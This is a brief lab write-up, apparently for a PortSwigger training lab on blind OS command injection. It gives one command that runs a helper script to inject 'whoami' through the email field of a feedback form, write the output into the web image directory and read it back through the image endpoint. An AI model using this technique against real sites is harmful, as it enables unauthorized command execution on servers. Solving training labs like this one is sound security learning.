# Blind OS command injection with output redirection

https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection

## Exploit

1. `python -m lib.cmdi.redirect <lab-url> --path /feedback/submit --param email --base x --cmd whoami --body 'csrf=<csrf>&name=x&email=x&subject=x&message=x' --outdir /var/www/images --file output.txt --read-path /image --read-param filename`
2. Read the command output from the retrieved file at the end of the run.
